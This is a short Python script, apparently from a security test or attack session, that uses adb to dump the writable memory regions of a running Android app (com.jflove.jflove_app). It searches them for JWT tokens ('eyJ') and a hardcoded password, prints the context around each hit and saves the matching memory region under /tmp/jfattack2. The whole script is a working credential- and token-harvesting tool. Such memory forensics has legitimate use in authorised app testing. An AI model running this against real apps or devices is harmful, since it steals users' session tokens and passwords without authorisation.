import subprocess, sys, re
ADB = "/home/tanjun/sdk/android-sdk/platform-tools/adb"
pid = subprocess.check_output([ADB,'shell','pidof','com.jflove.jflove_app']).decode().strip()
maps = subprocess.check_output([ADB,'shell','cat',f'/proc/{pid}/maps']).decode().splitlines()
print('pid', pid, 'maps', len(maps))
hits=[]
for line in maps:
    parts=line.split()
    if len(parts)<2 or not parts[1].startswith('rw'): continue
    a,b=[int(x,16) for x in parts[0].split('-')]
    size=b-a
    if size<=0 or size>1200*1024*1024: continue
    # align down to 64KB, read ceil
    start=(a//65536)*65536
    end=((b+65535)//65536)*65536
    cnt=(end-start)//65536
    skip=start//65536
    try:
        out=subprocess.run([ADB,'exec-out',f'dd if=/proc/{pid}/mem bs=65536 skip={skip} count={cnt} 2>/dev/null'],
                           capture_output=True, timeout=120).stdout
    except subprocess.TimeoutExpired:
        print('timeout', hex(a), parts[-1] if len(parts)>5 else ''); continue
    n_ej=out.count(b'eyJ')
    n_pw=out.count(b'Vm@Test1234')
    if n_ej or n_pw:
        print(f'REGION {hex(a)}-{hex(b)} size={size} eyJ={n_ej} pw={n_pw} label={parts[-1] if len(parts)>5 else ""}')
        if n_ej:
            i=out.find(b'eyJ')
            print('  ctx', repr(out[max(0,i-30):i+300]))
            hits.append((a,b,out))
print('done hits', len(hits))
if hits:
    a,b,out=hits[0]
    open('/tmp/jfattack2/android_hit_region.bin','wb').write(out)
    open('/tmp/jfattack2/android_hit_region_meta.txt','w').write(f'{hex(a)} {hex(b)}')
